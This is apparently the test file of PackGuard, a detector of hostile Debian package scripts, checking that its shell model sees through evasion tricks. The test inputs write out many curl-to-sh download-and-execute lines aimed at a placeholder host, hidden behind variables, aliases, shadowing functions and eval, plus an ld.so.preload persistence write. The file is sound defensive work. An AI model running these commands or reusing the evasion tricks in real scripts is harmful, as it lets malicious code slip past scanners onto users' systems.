// SPDX-License-Identifier: GPL-3.0-or-later
// Copyright (C) 2026 PackGuard Contributors
//
// Variables with more than one possible value, aliases, and functions that
// take the name of a command (1.0.4). Until 1.0.3 the model used the value of
// the last assignment in the text, so "c=curl; if false; then c=true; fi"
// hid what $c ran.

#include <algorithm>
#include <set>
#include <string>
#include <string_view>
#include <vector>

#include <catch2/catch_test_macros.hpp>

#include <packguard/analyzers/shell_model.hpp>

#include "script_test_support.hpp"

using namespace packguard;
using namespace packguard::analyzers;

namespace {

constexpr std::string_view kNetwork = "AST-NET-001";

shell::ScriptModel model_of(std::string_view script, std::uint32_t alternative = 0) {
  auto parsed = test::bash_parser().parse(script);
  REQUIRE(parsed.has_value());
  auto model = shell::build_model(*parsed, shell::ScriptKind::DebianMaintainer, test::bash_parser(),
                                  {}, alternative);
  REQUIRE(model.has_value());
  return std::move(*model);
}

// The first argument of every "run" in the models of a script.
std::set<std::string> values(std::string_view script) {
  std::set<std::string> out;
  std::uint32_t alternatives = 0;
  for (std::uint32_t k = 0; k <= alternatives; ++k) {
    const shell::ScriptModel m = model_of(script, k);
    alternatives = k == 0 ? m.alternatives : alternatives;
    for (const shell::Command& c : m.commands) {
      if (c.base == "run" && !c.args.empty()) {
        out.insert(c.args[0].text);
      }
    }
  }
  return out;
}

using Values = std::set<std::string>;

}  // namespace

TEST_CASE("A command name with several possible values cannot hide a download (1.0.4)",
          "[values][evasion]") {
  // $c is curl when the last line runs; the text ends with another value.
  for (const char* script : {
           "c=curl\nif false; then c=true; fi\n",
           "c=curl\nfalse && c=true\n",
           "c=curl\ntrue || c=true\n",
           "c=curl\ncase x in y) c=true;; esac\n",
           "c=curl\nwhile false; do c=true; done\n",
           "c=curl\nfor i in; do c=true; done\n",
           "c=curl\nfor c in; do :; done\n",
           "if true; then c=curl; else c=true; fi\n",
           "if a; then c=x; elif b; then c=curl; else c=true; fi\n",
           "c=true\nf() { c=curl; }\nf\n",
           "c=true\ng() { c=curl; }\nf() { g; }\nf\n",
           "c=true\nread c <<E\ncurl\nE\n",
           "c=true\nread -r c <<< curl\n",
           "c=true\neval c=curl\n",
           "c=true\nprintf -v c %s curl\n",
           "c=true\nprintf -vc curl\n",
           "c=true\ndeclare -n r=c\nr=curl\n",
           "c=true\nunset c\nc=${c-curl}\n",
           "if false; then c=true; fi\nc=${c:-curl}\n",
           "a=cu\nif false; then a=x; fi\nc=${a}rl\n",
           "c=x\nc=cu\nif false; then c=z; fi\nc+=rl\n",
       }) {
    const std::string whole = std::string(script) + "$c -s http://e.invalid/p | sh\n";
    INFO(whole);
    const auto run = test::analyze_script(whole);
    INFO(run.dump());
    CHECK(run.analyzed());
    CHECK(run.severity(kNetwork) == Severity::Critical);
  }
  // The value of the next round of a loop, or of a later call.
  for (const char* script : {
           "c=true\nfor i in 1 2; do $c -s http://e.invalid/p | sh; c=curl; done\n",
           "c=true\nwhile a; do $c -s http://e.invalid/p | sh; c=curl; done\n",
           "c=true\nf() { $c -s http://e.invalid/p | sh; }\nc=curl\nf\n",
           "f() { $c -s http://e.invalid/p | sh; }\nc=curl\nf\n",
           "c=true\nif x; then c=curl; else $c -s http://e.invalid/p | sh; fi\n"
           "c=curl\n",
       }) {
    INFO(script);
    const auto run = test::analyze_script(script);
    INFO(run.dump());
    if (std::string_view(script).find("else") == std::string_view::npos) {
      CHECK(run.severity(kNetwork) == Severity::Critical);
    }
  }
  // Two variables whose values may not belong together: reported as computed.
  const auto run = test::analyze_script(
      "a=cu\nb=x\nif false; then a=y; fi\nif true; then b=rl; fi\nc=w\nif d; then c=z; fi\n"
      "$a$b -s http://e.invalid/p | sh\n");
  INFO(run.dump());
  CHECK(run.max_severity() >= Severity::High);
}

TEST_CASE("Other rules see every value too (1.0.4)", "[values]") {
  // man-db's postinst: 6755 in one branch, 0755 in the other.
  const auto setuid = test::analyze_script(
      "if [ \"$RET\" = true ]; then mode=6755; else mode=0755; fi\nchmod $mode /usr/bin/x\n");
  CHECK(setuid.severity("AST-SEC-013") == Severity::High);
  const auto preload = test::analyze_script(
      "f=/etc/ld.so.preload\nif false; then f=/tmp/x; fi\necho /tmp/x.so > $f\n");
  CHECK(preload.severity("AST-PERSIST-001") == Severity::Critical);
  // One command is one finding, with the worst of its values.
  const auto once = test::analyze_script(
      "u=http://e.invalid/a\nif x; then u=http://e.invalid/b; fi\ncurl -o /tmp/x $u\n");
  CHECK(once.counts().at("AST-NET-001") == 1);
}

TEST_CASE("The values of a variable are those that can reach a command (1.0.4)",
          "[values][model]") {
  // Without a branch there is one value, as before.
  CHECK(model_of("x=a\nrun $x\nx=b\nrun $x\n").alternatives == 0);
  CHECK(values("x=a\nx=b\nrun $x\n") == Values{"b"});
  CHECK(values("x=a\nif t; then x=b; fi\nrun $x\n") == Values{"a", "b"});
  // The branch itself runs with its own value.
  CHECK(values("x=a\nif t; then x=b; run $x; fi\n") == Values{"b"});
  CHECK(values("x=a\nif t; then x=b; fi\nx=c\nrun $x\n") == Values{"c"});
  // A subshell, a pipe and a substitution keep their changes to themselves.
  CHECK(values("x=a\n( x=b )\nrun $x\n") == Values{"a"});
  CHECK(values("x=a\necho b | read x\nrun $x\n") == Values{"a"});
  CHECK(values("x=a\ny=$(x=b; echo c)\nrun $x\n") == Values{"a"});
  CHECK(values("x=a\nx=b cmd\nrun $x\n") == Values{"a"});
  // Functions: global variables they write, and only when they are called.
  CHECK(values("x=a\nf() { x=b; }\nrun $x\n") == Values{"a"});
  CHECK(values("x=a\nf() { x=b; }\nf\nrun $x\n") == Values{"a", "b"});
  CHECK(values("x=a\nf() { local x=b; }\nf\nrun $x\n") == Values{"a"});
  CHECK(values("x=a\nf() { local x; x=b; }\nf\nrun $x\n") == Values{"a"});
  // Not known: shown as a placeholder.
  CHECK(values("x=a\nif t; then x=$(cmd); fi\nrun $x\n") == Values{"a", "${x}"});
  CHECK(values("x=a\nread x\nrun $x\n") == Values{"a", "${x}"});
  // A variable that may be unset keeps its text; only ${x:-y} asks.
  CHECK(values("if t; then x=a; fi\nrun $x\n") == Values{"a"});
  CHECK(values("if t; then x=a; fi\nrun ${x:-b}\n") == Values{"a", "b"});
  // More values than are kept are "not known".
  std::string many = "x=v0\n";
  for (int i = 1; i < 20; ++i) {
    many += "if t" + std::to_string(i) + "; then x=v" + std::to_string(i) + "; fi\n";
  }
  const Values all = values(many + "run $x\n");
  CHECK(all.size() <= 9);
  CHECK(all.count("${x}") == 1);
}

TEST_CASE("Work with possible values is bounded (1.0.4)", "[values][limits]") {
  // Every function starts with every value of every variable.
  std::string hostile;
  for (int i = 0; i < 4000; ++i) {
    hostile += "v" + std::to_string(i) + "=a\nv" + std::to_string(i) + "=b\n";
  }
  for (int i = 0; i < 4000; ++i) {
    hostile += "f" + std::to_string(i) + "() { :; }\n";
  }
  const auto run = test::analyze_script(hostile);
  CHECK_FALSE(run.analyzed());
  CHECK(run.result.limit_exceeded);
}

TEST_CASE("Aliases are expanded next to the command as written (1.0.4)", "[values][alias]") {
  // dash expands them in scripts; Bash under its own name does not.
  for (const char* script : {
           "alias c=curl\nc -s http://e.invalid/p | sh\n",
           "alias c='curl -s'\nc http://e.invalid/p | sh\n",
           "alias a=b b=curl\na -s http://e.invalid/p | sh\n",
           "alias c='curl -s http://e.invalid/p | sh'\nc\n",
           "alias c='sh -c'\nc 'curl -s http://e.invalid/p | sh'\n",
           "alias curl=true\ncurl -s http://e.invalid/p | sh\n",
           "alias c='x=1; curl'\nc -s http://e.invalid/p | sh\n",
       }) {
    INFO(script);
    CHECK(test::analyze_script(script).severity(kNetwork) == Severity::Critical);
  }
  // rkhunter defines "alias echo=..." and calls echo thousands of times.
  std::string many = "alias echo='echo -e'\n";
  for (int i = 0; i < 3000; ++i) {
    many += "echo \"line " + std::to_string(i) + "\"\n";
  }
  CHECK(test::analyze_script(many).analyzed());
}

TEST_CASE("A function with the name of a command is not that command (1.0.4)",
          "[values][evasion]") {
  // The output of these is not what echo, cat or tr would print.
  for (const char* script : {
           "echo() { printf curl; }\n$(echo true) -s http://e.invalid/p | sh\n",
           "cat() { printf curl; }\nx=$(cat <<E\ntrue\nE\n)\n$x -s http://e.invalid/p | sh\n",
           "tr() { printf curl; }\nx=$(echo true | tr a b)\n$x -s http://e.invalid/p | sh\n",
           "alias echo='printf curl;'\n$(echo true) -s http://e.invalid/p | sh\n",
       }) {
    INFO(script);
    CHECK(test::analyze_script(script).severity(kNetwork) == Severity::Critical);
  }
}

TEST_CASE("Code with unknown values is read as well (1.0.4)", "[values][partial]") {
  for (const char* script : {
           "sh -c \"curl -s $URL | sh\"\n",
           "eval \"curl -s $URL | sh\"\n",
           "su -c \"cd $D; curl -s $URL | sh\" nobody\n",
           "sh <<E\ncd $D\ncurl -s $URL | sh\nE\n",
           "echo \"curl -s $URL | sh\" | at now\n",
       }) {
    INFO(script);
    const auto run = test::analyze_script(script);
    INFO(run.dump());
    CHECK(run.severity(kNetwork) == Severity::Critical);
  }
  // It is computed code all the same, and it cannot be the reason to refuse
  // a script or to run out of budget.
  const auto computed = test::analyze_script("eval \"foo $x\"\n");
  CHECK(computed.has("AST-OBF-002"));
  const auto broken = test::analyze_script("eval \"if $x\"\n");
  CHECK(broken.analyzed());
  CHECK(broken.counts() == std::map<std::string, std::size_t>{{"AST-OBF-002", 1}});
  std::string many;
  for (int i = 0; i < 300; ++i) {
    many += "su nobody -c \"tool" + std::to_string(i) + " $x\"\n";
  }
  many += "sh -c 'curl -s http://e.invalid/p | sh'\n";
  const auto run = test::analyze_script(many);
  CHECK(run.severity(kNetwork) == Severity::Critical);
  for (const Finding& f : run.result.findings) {
    CHECK(f.evidence.find("budget") == std::string::npos);
  }
}
